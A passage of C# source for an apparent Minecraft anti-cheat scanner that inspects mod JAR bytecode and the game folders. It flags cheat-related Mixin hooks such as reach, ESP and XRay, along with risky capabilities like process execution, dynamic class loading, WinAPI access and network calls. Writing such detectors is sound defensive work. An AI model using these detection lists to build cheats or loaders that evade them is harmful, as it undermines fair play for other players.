            foreach (Finding f in findings.Values) report.Findings.Add(f);
        }

        private static byte[] FindClassBytesInZip(ZipArchive zip, string classTarget, int depth)
        {
            if (zip == null || string.IsNullOrEmpty(classTarget) || depth > 2) return null;
            string exact = classTarget.Replace('\\', '/') + ".class";
            ZipArchiveEntry fallback = null;
            foreach (ZipArchiveEntry ze in zip.Entries)
            {
                string norm = ze.FullName.Replace('\\', '/').TrimEnd('/');
                if (string.Equals(norm, exact, StringComparison.OrdinalIgnoreCase))
                    return ReadEntryBytes(ze, 8 * 1024 * 1024);
                if (fallback == null && norm.EndsWith(".class", StringComparison.OrdinalIgnoreCase) &&
                    norm.IndexOf(classTarget, StringComparison.OrdinalIgnoreCase) >= 0)
                    fallback = ze;
            }
            if (fallback != null) return ReadEntryBytes(fallback, 8 * 1024 * 1024);
            if (depth < 2)
            {
                foreach (ZipArchiveEntry ze in zip.Entries)
                {
                    string norm = ze.FullName.Replace('\\', '/');
                    if (norm.EndsWith(".jar", StringComparison.OrdinalIgnoreCase) && ze.Length > 0 && ze.Length < 40 * 1024 * 1024)
                    {
                        try
                        {
                            byte[] nb = ReadEntryBytes(ze, 40 * 1024 * 1024);
                            using (MemoryStream nms = new MemoryStream(nb))
                            using (ZipArchive nzip = new ZipArchive(nms, ZipArchiveMode.Read))
                            {
                                byte[] found = FindClassBytesInZip(nzip, classTarget, depth + 1);
                                if (found != null) return found;
                            }
                        }
                        catch { }
                    }
                }
            }
            return null;
        }

        // Full bytecode code-view for a specific class inside a .jar (methods, Mixin targets, field writes, calls, string literals)
        public static List<string> InspectClassInJar(string jarPath, string evidenceHint)
        {
            List<string> outLines = new List<string>();
            if (string.IsNullOrEmpty(jarPath) || !File.Exists(jarPath)) return outLines;
            try
            {
                string classTarget = "";
                string methodHint = "";
                if (!string.IsNullOrEmpty(evidenceHint))
                {
                    // Extract class path from hints like "com/foo/Bar.method() -> ..." or "Класс: com/foo/Bar" or dotted "ru.arktik.Cheat"
                    Match m = Regex.Match(evidenceHint, "([A-Za-z0-9_$-]+(?:/[A-Za-z0-9_$-]+)+)");
                    if (m.Success) classTarget = m.Groups[1].Value;
                    else
                    {
                        Match dm = Regex.Match(evidenceHint, "([A-Za-z0-9_$-]+(?:\\.[A-Za-z0-9_$-]+){2,})");
                        if (dm.Success) classTarget = dm.Groups[1].Value.Replace('.', '/');
                    }
                    Match mm = Regex.Match(evidenceHint, "\\.([A-Za-z0-9_$<>-]+)\\(");
                    if (mm.Success) methodHint = mm.Groups[1].Value;
                }
                using (ZipArchive zip = ZipFile.OpenRead(jarPath))
                {
                    byte[] bytes = FindClassBytesInZip(zip, classTarget, 0);
                    if (bytes == null || bytes.Length == 0) return outLines;

                    ParsedClass pc = JvmClassParser.Parse(bytes, classTarget + ".class");
                    if (pc == null || pc.ParseFailed) return outLines;

                    outLines.Add("класс: " + pc.ThisClass + (string.IsNullOrEmpty(pc.SuperClass) ? "" : (" extends " + pc.SuperClass)));
                    if (pc.MixinTargetClasses.Count > 0)
                        outLines.Add("@Mixin цель: " + string.Join(", ", pc.MixinTargetClasses.ToArray()));
                    if (pc.Fields.Count > 0)
                    {
                        outLines.Add("");
                        outLines.Add("── поля класса (" + pc.Fields.Count + ") ──");
                        for (int i = 0; i < Math.Min(25, pc.Fields.Count); i++)
                            outLines.Add("  field " + pc.Fields[i].Name + " : " + pc.Fields[i].Descriptor);
                    }
                    if (pc.Methods.Count > 0)
                    {
                        outLines.Add("");
                        outLines.Add("── методы и вызовы (" + pc.Methods.Count + ") ──");
                        for (int i = 0; i < Math.Min(35, pc.Methods.Count); i++)
                        {
                            MethodInfo mi = pc.Methods[i];
                            bool isTargetMethod = (!string.IsNullOrEmpty(methodHint) && string.Equals(mi.Name, methodHint, StringComparison.OrdinalIgnoreCase));
                            foreach (AnnotationInfo ann in mi.Annotations)
                                outLines.Add((isTargetMethod ? ">> @" : "  @") + ann.TypeDesc.TrimStart('L').TrimEnd(';'));
                            outLines.Add((isTargetMethod ? ">> " : "  ") + mi.Name + mi.Descriptor);
                            foreach (FieldWriteOp fw in mi.FieldWrites)
                                outLines.Add((isTargetMethod ? ">>   putfield " : "    putfield ") + fw.Field.Owner + "." + fw.Field.Name + " <- " + (fw.ConstHint ?? "val"));
                            int shownCalls = 0;
                            HashSet<string> seenC = new HashSet<string>(StringComparer.Ordinal);
                            foreach (MemberRef mr in mi.MethodCalls)
                            {
                                if (mr.Owner.StartsWith("java/lang/Object") || mr.Owner.StartsWith("java/lang/StringBuilder")) continue;
                                string ck = mr.Owner + "." + mr.Name;
                                if (seenC.Add(ck) && shownCalls++ < 14)
                                {
                                    bool hitCall = isTargetMethod || (!string.IsNullOrEmpty(evidenceHint) && evidenceHint.IndexOf(mr.Name, StringComparison.OrdinalIgnoreCase) >= 0 && mr.Name.Length >= 5);
                                    outLines.Add((hitCall ? ">>   call " : "    call ") + mr.Owner + "." + mr.Name + mr.Descriptor);
                                }
                            }
                        }
                    }
                    if (pc.AllStrings.Count > 0)
                    {
                        outLines.Add("");
                        outLines.Add("── строковые константы (" + pc.AllStrings.Count + ") ──");
                        int shownS = 0;
                        foreach (string s in pc.AllStrings)
                        {
                            if (s.Length < 3 || s.Length > 140) continue;
                            outLines.Add("  \"" + s.Replace("\r", "\\r").Replace("\n", "\\n") + "\"");
                            if (++shownS >= 25) break;
                        }
                    }
                }
            }
            catch { }
            return outLines;
        }

        private static bool IsWordBoundaryChar(char c)
        {
            return char.IsLetterOrDigit(c) || c == '_';
        }

        public static bool MatchesWordBoundary(string text, string pat)
        {
            int idx = text.IndexOf(pat, StringComparison.Ordinal);
            while (idx >= 0)
            {
                bool leftOk = (idx == 0) || !IsWordBoundaryChar(text[idx - 1]);
                int end = idx + pat.Length;
                bool rightOk = (end >= text.Length) || !IsWordBoundaryChar(text[end]);
                if (leftOk && rightOk) return true;
                idx = text.IndexOf(pat, idx + 1, StringComparison.Ordinal);
            }
            return false;
        }

        private static readonly string[] TrustedOptPrefixes = new string[]
        {
            "net/caffeinemc/mods/lithium/", "me/jellysquid/mods/lithium/",
            "net/caffeinemc/mods/sodium/", "me/jellysquid/mods/sodium/",
            "me/flashyreese/mods/sodiumextra/", "me/flashyreese/mods/reeses_sodium_options/",
            "net/irisshaders/iris/", "net/coderbot/iris/",
            "ca/fxco/moreculling/", "dev/tr7zw/entityculling/", "eu/midnightdust/cullleaves/",
            "org/embeddedt/modernfix/", "com/ishland/c2me/", "com/ishland/vmp/",
            "net/raphimc/immediatelyfast/", "me/steinborn/krypton/",
            "dev/ferritecore/", "malte0811/ferritecore/",
            "ca/spottedleaf/starlight/", "ca/spottedleaf/moonrise/",
            "net/vulkanmod/vulkan/", "link/infra/indium/"
        };

        private static bool IsTrustedOptimizationSource(string clsOrSrc)
        {
            if (string.IsNullOrEmpty(clsOrSrc)) return false;
            string norm = clsOrSrc.Replace('.', '/').ToLowerInvariant();
            for (int i = 0; i < TrustedOptPrefixes.Length; i++)
                if (norm.StartsWith(TrustedOptPrefixes[i])) return true;
            return false;
        }

        private static bool IsPureGuiClass(ParsedClass pc) { return pc.SuperClass == "net/minecraft/class_437" || pc.SuperClass.EndsWith("/Screen") || pc.SuperClass == "net/minecraft/class_465" || pc.SuperClass.EndsWith("/HandledScreen") || pc.SuperClass.EndsWith("/AbstractContainerScreen"); }

        private static void AnalyzeMixinClass(ParsedClass pc, Dictionary<string, Dictionary<string, string>> refmap, bool allowOptExempt, Action<string, string, string, string, string, string, string> addFinding, HashSet<string> allMixinTargets, HashSet<string> coreMixinTargets)
        {
            Dictionary<string, string> classRefmap = null;
            if (!refmap.TryGetValue(pc.ThisClass, out classRefmap)) refmap.TryGetValue(pc.ThisClass.Replace('/', '.'), out classRefmap);
            bool clsExpandsBox = pc.AllMethodRefs.Any(delegate(MemberRef x)
            {
                return (x.Owner == "net/minecraft/class_238" || x.Owner.EndsWith("/Box") || x.Owner.EndsWith("/AABB")) &&
                       (x.Name == "method_1014" || x.Name == "method_1009" || x.Name == "expand" || x.Name == "inflate");
            });
            bool optExempt = allowOptExempt && IsTrustedOptimizationSource(pc.ThisClass) && !clsExpandsBox;

            foreach (MethodInfo mi in pc.Methods)
            {
                foreach (AnnotationInfo ann in mi.Annotations)
                {
                    bool isHook = ann.TypeDesc.Contains("/injection/Inject;") || ann.TypeDesc.Contains("/injection/Redirect;") || ann.TypeDesc.Contains("/injection/ModifyArg") || ann.TypeDesc.Contains("/injection/ModifyVariable;") || ann.TypeDesc.Contains("/injection/ModifyConstant;") || ann.TypeDesc.Contains("/Overwrite;") || ann.TypeDesc.Contains("/ModifyReturnValue;") || ann.TypeDesc.Contains("/ModifyExpressionValue;") || ann.TypeDesc.Contains("/WrapOperation;") || ann.TypeDesc.Contains("/WrapWithCondition;");
                    bool isAccessor = ann.TypeDesc.Contains("/gen/Accessor;") || ann.TypeDesc.Contains("/gen/Invoker;");
                    List<string> rawTargets = new List<string>();
                    List<string> vals;
                    if (ann.Values.TryGetValue("method", out vals)) rawTargets.AddRange(vals);
                    if (ann.Values.TryGetValue("value", out vals)) rawTargets.AddRange(vals);
                    foreach (AnnotationInfo nested in ann.Nested) { List<string> atT; if (nested.Values.TryGetValue("target", out atT)) rawTargets.AddRange(atT); }
                    if (isAccessor && rawTargets.Count == 0) rawTargets.Add(mi.Name);

                    foreach (string rt in rawTargets)
                    {
                        string resolved = (classRefmap != null && classRefmap.ContainsKey(rt)) ? classRefmap[rt] : rt;
                        foreach (string targetCls in pc.MixinTargetClasses) AnalyzeMixinTargetSignature(pc.ThisClass + "." + mi.Name, rt, "L" + targetCls + ";" + resolved, optExempt, addFinding, allMixinTargets, coreMixinTargets);
                        if (pc.MixinTargetClasses.Count == 0) AnalyzeMixinTargetSignature(pc.ThisClass + "." + mi.Name, rt, resolved, optExempt, addFinding, allMixinTargets, coreMixinTargets);
                    }

                    if (isHook)
                    {
                        foreach (string targetCls in pc.MixinTargetClasses)
                        {
                            if (McSymbols.IsClientConnectionOrNetHandler(targetCls))
                            {
                                foreach (string rc in pc.ReferencedClasses)
                                    if (McSymbols.IsVelocityPacket(rc)) addFinding("velocity", "cheat", "high", "Анти-отдача (Velocity)", "Сетевой Mixin перехватывает пакеты отдачи/взрывов.", "Высокая", pc.ThisClass + " -> " + rc);
                                if (mi.Descriptor.Contains("class_2743") || mi.Descriptor.Contains("EntityVelocityUpdate") || mi.Descriptor.Contains("SetEntityMotion"))
                                    addFinding("velocity", "cheat", "high", "Анти-отдача (Velocity)", "Mixin перехватывает обработчик пакета отдачи.", "Высокая", pc.ThisClass + "." + mi.Name + mi.Descriptor);
                            }
                            if (targetCls == "net/minecraft/class_2535" || targetCls.EndsWith("/ClientConnection") || targetCls.EndsWith("/Connection"))
                            {
                                bool isCanc = ann.Values.ContainsKey("cancellable") && ann.Values["cancellable"].Contains("true");
                                foreach (string rt in rawTargets)
                                {
                                    string res = (classRefmap != null && classRefmap.ContainsKey(rt)) ? classRefmap[rt] : rt;
                                    if (isCanc && (res.Contains("method_10743") || res.Contains("method_52906") || res.Contains("send(")))
                                        addFinding("packet_cancel", "cheat", "medium", "Перехват и отмена исходящих пакетов (Blink)", "Mixin в ClientConnection.send с cancellable=true.", "Средняя", pc.ThisClass + " -> ClientConnection.send");
                                }
                            }
                            if (McSymbols.IsCamera(targetCls) && pc.AllMethodRefs.Any(delegate(MemberRef x) { return x.Name == "method_19327" || x.Name == "setPos" || x.Name == "setPosition"; }))
                                addFinding("freecam", "cheat", "medium", "Свободная камера (Freecam)", "Mixin в Camera принудительно меняет позицию камеры.", "Средняя", pc.ThisClass + " -> Camera");
                        }
                    }
                }
            }
        }

        private static void AnalyzeMixinTargetSignature(string source, string rawKey, string target, bool optExempt, Action<string, string, string, string, string, string, string> addFinding, HashSet<string> allMixinTargets, HashSet<string> coreMixinTargets)
        {
            if (string.IsNullOrEmpty(target)) return;
            string owner = "";
            if (target.StartsWith("L")) { int semi = target.IndexOf(';'); if (semi > 1) { owner = target.Substring(1, semi - 1).Replace('.', '/'); allMixinTargets.Add(owner); if (McSymbols.IsCoreGameplayClass(owner)) coreMixinTargets.Add(owner); } }

            bool isTargetingMargin = target.Contains("method_5871") || target.Contains("getTargetingMargin") || target.Contains("getPickRadius") || target.Contains("m_6143_");
            bool isBoundingBox = target.Contains("method_5829") || target.Contains("getBoundingBox") || target.Contains("m_20191_");
            if ((string.IsNullOrEmpty(owner) || McSymbols.IsAnyEntityLike(owner)) && (isTargetingMargin || (isBoundingBox && !optExempt)))
                addFinding("hitboxes", "cheat", "high", "Меняет хитбоксы существ", "Mixin перехватывает Entity.getBoundingBox / getTargetingMargin.", "Высокая", source + " -> " + target);
            if ((string.IsNullOrEmpty(owner) || McSymbols.IsAnyEntityLike(owner)) && (target.Contains("method_5767") || target.Contains("method_5756") || target.Contains("isInvisible") || target.Contains("m_20145_") || target.Contains("m_20177_")))
                addFinding("see_invisibles", "cheat", "high", "Видит невидимых", "Mixin перехватывает Entity.isInvisible / isInvisibleTo.", "Высокая", source + " -> " + target);
            if (target.Contains("method_27022") || target.Contains("hasOutline") || target.Contains("shouldEntityAppearGlowing") || ((string.IsNullOrEmpty(owner) || McSymbols.IsAnyEntityLike(owner)) && (target.Contains("method_5851") || target.Contains("isGlowing") || target.Contains("isCurrentlyGlowing"))))
                addFinding("entity_esp", "cheat", "high", "Существа сквозь стены (ESP)", "Mixin перехватывает hasOutline / isGlowing.", "Высокая", source + " -> " + target);
            if (!optExempt && (string.IsNullOrEmpty(owner) || McSymbols.IsAbstractBlockOrState(owner)) && (target.Contains("method_9549") || target.Contains("method_26220") || target.Contains("getCollisionShape") || target.Contains("m_5939_") || target.Contains("m_60742_")))
                addFinding("block_collision", "cheat", "high", "Меняет коллизию блоков", "Mixin перехватывает getCollisionShape блоков/жидкостей.", "Высокая", source + " -> " + target);
            if (!optExempt && (string.IsNullOrEmpty(owner) || McSymbols.IsAbstractBlockOrState(owner)) && (target.Contains("method_9607") || target.Contains("shouldDrawSide") || target.Contains("shouldRenderFace") || target.Contains("m_152444_")))
                addFinding("block_esp", "cheat", "high", "Блоки сквозь стены", "Mixin перехватывает Block.shouldDrawSide (XRay).", "Высокая", source + " -> " + target);
            if (McSymbols.IsRenderTickCounter(owner) || target.Contains("class_317") || target.Contains("class_9779") || target.Contains("method_60641") || target.Contains("method_1658") || target.Contains("beginRenderTick"))
                addFinding("timer", "cheat", "high", "Меняет ход игрового таймера", "Mixin перехватывает RenderTickCounter (Timer).", "Высокая", source + " -> " + target);
            if ((string.IsNullOrEmpty(owner) || McSymbols.IsLivingEntity(owner) || McSymbols.IsClientPlayer(owner)) && (target.Contains("method_6128") || target.Contains("isFallFlying") || target.Contains("isGliding") || target.Contains("m_21255_")))
                addFinding("elytra_spoof", "cheat", "high", "Подмена полёта на элитрах", "Mixin перехватывает LivingEntity.isFallFlying / isGliding.", "Высокая", source + " -> " + target);
            if (target.Contains("method_55755") || target.Contains("method_55754") || target.Contains("method_2904") || target.Contains("getEntityInteractionRange") || target.Contains("getBlockInteractionRange") || target.Contains("getReachDistance") || (McSymbols.IsGameRenderer(owner) && (target.Contains("method_3190") || target.Contains("method_56153") || target.Contains("updateTargetedEntity") || target.Contains("findCrosshairTarget"))))
                addFinding("reach", "cheat", "high", "Увеличение дальности атаки (Reach)", "Mixin перехватывает дистанцию атаки/взаимодействия.", "Высокая", source + " -> " + target);
            if (target.Contains("field_1752") || target.Contains("itemUseCooldown") || target.Contains("rightClickDelay"))
                addFinding("fast_place", "cheat", "high", "Без задержки ПКМ", "Mixin модифицирует itemUseCooldown.", "Высокая", source + " -> " + target);
            if (target.Contains("field_6228") || target.Contains("jumpingCooldown") || target.Contains("noJumpDelay"))
                addFinding("no_jump_delay", "cheat", "medium", "Убирает задержку прыжка (NoJumpDelay)", "Mixin модифицирует jumpingCooldown (мелкий твик).", "Средняя", source + " -> " + target);
            if (McSymbols.IsClientPlayer(owner) && (target.Contains("method_6115") || target.Contains("isUsingItem")))
                addFinding("no_slow", "cheat", "high", "Отмена замедления (NoSlow)", "Mixin перехватывает ClientPlayerEntity.isUsingItem.", "Высокая", source + " -> " + target);
            if (McSymbols.IsClientPlayer(owner) && (target.Contains("method_3136") || target.Contains("sendMovementPackets") || target.Contains("sendPosition")))
                addFinding("silent_rotation", "cheat", "high", "Подмена углов/движения (Silent Rotation)", "Mixin перехватывает ClientPlayerEntity.sendMovementPackets.", "Высокая", source + " -> " + target);
            if ((string.IsNullOrEmpty(owner) || McSymbols.IsMinecraftClient(owner)) && (target.Contains("method_1536") || target.Contains("doAttack") || target.Contains("startAttack")))
                addFinding("auto_attack", "cheat", "high", "Атакует без клика игрока (Mixin doAttack)", "Mixin/Invoker получает прямой вызов MinecraftClient.doAttack (TriggerBot/AutoClicker).", "Высокая", source + " -> " + target);
            if ((string.IsNullOrEmpty(owner) || owner == "net/minecraft/class_312" || owner.EndsWith("/Mouse") || owner.EndsWith("/MouseHandler")) && (target.Contains("method_1601") || target.Contains("onMouseButton")))
                addFinding("auto_click", "cheat", "high", "Эмуляция кликов мыши (Mixin onMouseButton)", "Mixin/Invoker перехватывает или вызывает Mouse.onMouseButton (Ghost AutoClicker/TriggerBot).", "Высокая", source + " -> " + target);
            if ((string.IsNullOrEmpty(owner) || McSymbols.IsAnyEntityLike(owner)) && (target.Contains("method_5872") || target.Contains("changeLookDirection")))
                addFinding("aim_assist", "cheat", "high", "Доводка прицела (Mixin changeLookDirection)", "Mixin перехватывает/вызывает Entity.changeLookDirection (AimAssist).", "Высокая", source + " -> " + target);
        }

        private static void CheckCapabilitiesCall(string thisClass, string methodName, MemberRef m, Action<string, string, string, string, string, string, string> addFinding)
        {
            string ev = thisClass + "." + methodName + "() -> " + m.Owner + "." + m.Name;
            if ((m.Owner == "java/lang/System" || m.Owner == "java/lang/Runtime") && (m.Name == "load" || m.Name == "loadLibrary"))
                addFinding("cap_jni_load", "capability", "high", "Загрузка нативных библиотек (JNI / DLL)", "Вызов System.load / loadLibrary.", "Высокая", ev);
            if (m.Owner.StartsWith("com/sun/jna/") || m.Owner.Contains("User32") || m.Owner.Contains("Kernel32"))
                addFinding("cap_jna", "capability", "high", "Низкоуровневый доступ к WinAPI (JNA)", "Работа с WinAPI (кликер/память/хуки).", "Высокая", ev);
            if ((m.Owner == "java/lang/Runtime" && m.Name == "exec") || (m.Owner == "java/lang/ProcessBuilder" && m.Name == "start"))
                addFinding("cap_process_exec", "capability", "high", "Запуск внешних программ / команд ОС", "Вызов Runtime.exec / ProcessBuilder.start.", "Высокая", ev);
            if ((m.Owner == "java/lang/ClassLoader" && m.Name == "defineClass") || m.Owner == "java/net/URLClassLoader" || (m.Owner == "java/lang/invoke/MethodHandles$Lookup" && m.Name == "defineClass") || (m.Owner == "sun/misc/Unsafe" && m.Name == "defineClass"))
                addFinding("cap_dyn_classload", "capability", "high", "Динамическая загрузка классов в память", "Загрузка байткода в рантайме (лоадер/инжект).", "Высокая", ev);
            if ((m.Owner == "java/lang/reflect/AccessibleObject" || m.Owner == "java/lang/reflect/Field" || m.Owner == "java/lang/reflect/Method") && m.Name == "setAccessible")
                addFinding("cap_reflection", "capability", "low", "Использование рефлексии (setAccessible)", "Обход модификаторов доступа Java.", "Средняя", ev);
            if (m.Owner == "java/net/HttpURLConnection" || m.Owner == "javax/net/ssl/HttpsURLConnection" || m.Owner == "java/net/http/HttpClient" || m.Owner == "java/net/Socket" || (m.Owner == "java/net/URL" && (m.Name == "openConnection" || m.Name == "openStream")))
                addFinding("cap_network", "capability", "medium", "Сетевая активность (HTTP / Socket)", "Внешние сетевые запросы (авторизация/лоадер/вебхук).", "Средняя", ev);
            if (m.Owner == "javax/crypto/Cipher" && m.Name == "doFinal")
                addFinding("cap_crypto", "capability", "medium", "Шифрование / расшифровка данных (Cipher)", "Расшифровка полезной нагрузки или строк в рантайме.", "Средняя", ev);
            if (m.Owner.StartsWith("java/lang/instrument/") || m.Owner.StartsWith("com/sun/tools/attach/"))
                addFinding("cap_instrumentation", "capability", "high", "Подмена байткода через JVM Instrumentation", "Использование JVM Attach / Instrumentation API.", "Высокая", ev);
        }

        private static void ParseFabricModJson(string text, ModReport report, List<string> declaredMixins)
        {
            try
            {
                var obj = Json.DeserializeObject(text) as Dictionary<string, object>;
                if (obj == null) return;
                if (obj.ContainsKey("name") && obj["name"] != null) report.ModName = obj["name"].ToString();
                if (obj.ContainsKey("id") && obj["id"] != null) report.ModId = obj["id"].ToString();
                if (obj.ContainsKey("version") && obj["version"] != null) report.ModVersion = obj["version"].ToString();
            }
            catch { }
        }
        private static void ParseQuiltModJson(string text, ModReport report)
        {
            try
            {
                var obj = Json.DeserializeObject(text) as Dictionary<string, object>;
                if (obj == null || !obj.ContainsKey("quilt_loader")) return;
                var ql = obj["quilt_loader"] as Dictionary<string, object>;
                if (ql == null) return;
                if (ql.ContainsKey("id") && ql["id"] != null) report.ModId = ql["id"].ToString();
                if (ql.ContainsKey("version") && ql["version"] != null) report.ModVersion = ql["version"].ToString();
                if (ql.ContainsKey("metadata")) { var meta = ql["metadata"] as Dictionary<string, object>; if (meta != null && meta.ContainsKey("name") && meta["name"] != null) report.ModName = meta["name"].ToString(); }
            }
            catch { }
        }
        private static void ParseModsToml(string text, ModReport report)
        {
            try
            {
                Match m1 = Regex.Match(text, "displayName\\s*=\\s*\"([^\"]+)\""); if (m1.Success) report.ModName = m1.Groups[1].Value;
                Match m2 = Regex.Match(text, "modId\\s*=\\s*\"([^\"]+)\""); if (m2.Success) report.ModId = m2.Groups[1].Value;
                Match m3 = Regex.Match(text, "version\\s*=\\s*\"([^\"]+)\""); if (m3.Success && !m3.Groups[1].Value.Contains("${")) report.ModVersion = m3.Groups[1].Value;
            }
            catch { }
        }
        private static void ParseMcmodInfo(string text, ModReport report)
        {
            try
            {
                var arr = Json.DeserializeObject(text) as object[]; if (arr == null || arr.Length == 0) return;
                var obj = arr[0] as Dictionary<string, object>; if (obj == null) return;
                if (obj.ContainsKey("name") && obj["name"] != null) report.ModName = obj["name"].ToString();
                if (obj.ContainsKey("modid") && obj["modid"] != null) report.ModId = obj["modid"].ToString();
                if (obj.ContainsKey("version") && obj["version"] != null) report.ModVersion = obj["version"].ToString();
            }
            catch { }
        }
        private static void ParseManifest(string text, ModReport report, List<string> anomalies)
        {
            foreach (string line in text.Split(new char[] { '\r', '\n' }, StringSplitOptions.RemoveEmptyEntries))
            {
                if (line.StartsWith("Premain-Class:", StringComparison.OrdinalIgnoreCase) || line.StartsWith("Agent-Class:", StringComparison.OrdinalIgnoreCase) || line.StartsWith("Can-Retransform-Classes:", StringComparison.OrdinalIgnoreCase))
                    anomalies.Add("MANIFEST.MF: " + line.Trim());
                if (string.IsNullOrEmpty(report.ModVersion) && line.StartsWith("Implementation-Version:", StringComparison.OrdinalIgnoreCase))
                    report.ModVersion = line.Substring("Implementation-Version:".Length).Trim();
            }
        }
        private static void ParseMixinConfigJson(string text, List<string> declaredMixins)
        {
            try
            {
                var obj = Json.DeserializeObject(text) as Dictionary<string, object>; if (obj == null) return;
                string pkg = obj.ContainsKey("package") && obj["package"] != null ? obj["package"].ToString().Replace('.', '/') : "";
                foreach (string k in new string[] { "mixins", "client", "server" })
                {
                    if (!obj.ContainsKey(k)) continue;
                    object[] arr = obj[k] as object[]; if (arr == null) continue;
                    foreach (object it in arr) if (it is string) declaredMixins.Add((pkg.Length > 0 ? pkg + "/" : "") + ((string)it).Replace('.', '/'));
                }
            }
            catch { }
        }
        private static void ParseRefmapJson(string text, Dictionary<string, Dictionary<string, string>> refmap)
        {
            try
            {
                var obj = Json.DeserializeObject(text) as Dictionary<string, object>; if (obj == null) return;
                if (obj.ContainsKey("mappings")) ExtractRefmapDict(obj["mappings"] as Dictionary<string, object>, refmap);
                if (obj.ContainsKey("data")) { var data = obj["data"] as Dictionary<string, object>; if (data != null) foreach (var kv in data) ExtractRefmapDict(kv.Value as Dictionary<string, object>, refmap); }
            }
            catch { }
        }
        private static void ExtractRefmapDict(Dictionary<string, object> mappings, Dictionary<string, Dictionary<string, string>> refmap)
        {
            if (mappings == null) return;
            foreach (var kv in mappings)
            {
                var inner = kv.Value as Dictionary<string, object>; if (inner == null) continue;
                Dictionary<string, string> dest;
                if (!refmap.TryGetValue(kv.Key, out dest)) { dest = new Dictionary<string, string>(StringComparer.Ordinal); refmap[kv.Key] = dest; }
                foreach (var m in inner) if (m.Value != null) dest[m.Key] = m.Value.ToString();
            }
        }
        private static string ReadEntryText(ZipArchiveEntry entry) { using (Stream s = entry.Open()) using (StreamReader sr = new StreamReader(s, Encoding.UTF8, true)) return sr.ReadToEnd(); }
        private static byte[] ReadEntryBytes(ZipArchiveEntry entry, int maxBytes)
        {
            using (Stream s = entry.Open()) using (MemoryStream ms = new MemoryStream())
            {
                byte[] buf = new byte[16384]; int r, tot = 0;
                while ((r = s.Read(buf, 0, buf.Length)) > 0) { tot += r; if (tot > maxBytes) throw new InvalidDataException("Oversize"); ms.Write(buf, 0, r); }
                return ms.ToArray();
            }
        }
        private static byte[] ReadEntryHeader(ZipArchiveEntry entry, int count)
        {
            try
            {
                using (Stream s = entry.Open())
                {
                    byte[] buf = new byte[count]; int got = 0;
                    while (got < count) { int n = s.Read(buf, got, count - got); if (n <= 0) break; got += n; }
                    return got < count ? null : buf;
                }
            }
            catch { return null; }
        }
    }

    // ========================================================================
    // Windows Forensics, Resourcepacks, Configs, Logs (.log + .log.gz), RecycleBin
    // ========================================================================
    public static class ForensicScanner
    {
        private static readonly JavaScriptSerializer Json = new JavaScriptSerializer { MaxJsonLength = int.MaxValue };

        public static string ToJson(FullSsReport report) { return Json.Serialize(report); }

        private static bool IsBenignTempInstaller(string pathLow)
        {
            if (string.IsNullOrEmpty(pathLow)) return false;
            string fn = Path.GetFileName(pathLow);
            return fn.Contains("vs_setup") || fn.Contains("bootstrapper") || fn.Contains("vc_redist") ||
                   fn.Contains("vcredist") || fn.StartsWith("unins0") || fn.Contains("webview2") ||
                   fn.Contains("onedrive") || fn.Contains("crashpad") || fn.Contains("squirrel") ||
                   fn.Contains("dotnet") || fn.Contains("dxsetup") || fn.Contains("nvidia") ||
                   fn.Contains("msedge") || fn.Contains("chrome_") || fn.Contains("firefox") ||
                   fn.Contains("discord") || fn.Contains("steam") || fn.Contains("epicgames") ||
                   fn == "update.exe" || fn == "updater.exe" || fn == "setup.exe" || fn == "installer.exe";
        }

        private static SigDef MatchDiskSignature(string text)
        {
            if (string.IsNullOrEmpty(text)) return null;
            string low = text.ToLowerInvariant();
            if (low.Contains("mc_checker") || low.Contains("mc-static-report") || low.Contains("mc_ss_report") || low.Contains("enjoy.bat") || low.Contains("enjoy_report")) return null;
            bool isVpnXray = low.Contains("amnezia") || low.Contains("v2ray") || low.Contains("nekoray") ||
                             low.Contains("nekobox") || low.Contains("hiddify") || low.Contains("tun2socks") ||
                             low.Contains("sing-box") || low.Contains("xray-core") || low.Contains("happ\\");
            foreach (SigDef sig in SignatureDatabase.All)
            {
                if (!sig.DiskScan) continue;
                if (isVpnXray && (sig.Pattern == "xray" || sig.Pattern == "x-ray")) continue;
                if (low.Contains(sig.Pattern) && (!sig.RequireBoundary || JarStaticAnalyzer.MatchesWordBoundary(low, sig.Pattern)))
                    return sig;
            }
            return null;
        }

        // 1. Scan Resourcepacks (XRay textures/models, hidden JAR/DLL/EXE)
        public static void ScanResourcepacks(List<string> gameDirs, List<ForensicAlert> alerts)
        {
            HashSet<string> scanned = new HashSet<string>(StringComparer.OrdinalIgnoreCase);
            foreach (string gd in gameDirs)
            {
                string rpDir = Path.Combine(gd, "resourcepacks");
                if (!Directory.Exists(rpDir) || !scanned.Add(Path.GetFullPath(rpDir))) continue;

                try
                {
                    foreach (string zipPath in Directory.GetFiles(rpDir, "*.zip"))
                    {
                        string fn = Path.GetFileName(zipPath);
                        SigDef sig = MatchDiskSignature(fn);
                        if (sig != null)
                        {
                            alerts.Add(MakeAlert("resourcepack", "high", "Подозрительный ресурспак: " + sig.Label, "Название архива ресурспака совпало с сигнатурой.", zipPath, File.GetLastWriteTime(zipPath)));
                        }
                        InspectResourcepackZip(zipPath, alerts);
                    }
                    foreach (string dirPath in Directory.GetDirectories(rpDir))
                    {
                        string dn = Path.GetFileName(dirPath);
                        SigDef sig = MatchDiskSignature(dn);
                        if (sig != null)
                            alerts.Add(MakeAlert("resourcepack", "high", "Подозрительный ресурспак (папка): " + sig.Label, "Имя папки ресурспака совпало с сигнатурой.", dirPath, Directory.GetLastWriteTime(dirPath)));
                        InspectResourcepackFolder(dirPath, alerts);
                    }
                    // Check hidden .jar/.exe/.dll dropped directly into resourcepacks!
                    foreach (string f in Directory.GetFiles(rpDir))
                    {
                        string ext = Path.GetExtension(f).ToLowerInvariant();
                        if (ext == ".jar" || ext == ".exe" || ext == ".dll")
                            alerts.Add(MakeAlert("resourcepack", "high", "Скрытый исполняемый файл в resourcepacks", "В папке ресурспаков лежит " + ext + " файл!", f, File.GetLastWriteTime(f)));
                    }
                }
                catch { }
            }
        }

        private static void InspectResourcepackZip(string zipPath, List<ForensicAlert> alerts)
        {
            try
            {
                using (FileStream fs = new FileStream(zipPath, FileMode.Open, FileAccess.Read, FileShare.ReadWrite))
                using (ZipArchive zip = new ZipArchive(fs, ZipArchiveMode.Read))
                {
                    int xrayModelHits = 0;
                    bool packMetaXray = false;
                    foreach (ZipArchiveEntry e in zip.Entries)
                    {
                        string low = e.FullName.ToLowerInvariant();
                        if (low.EndsWith(".jar") || low.EndsWith(".dll") || low.EndsWith(".exe") || low.EndsWith(".class"))
                        {
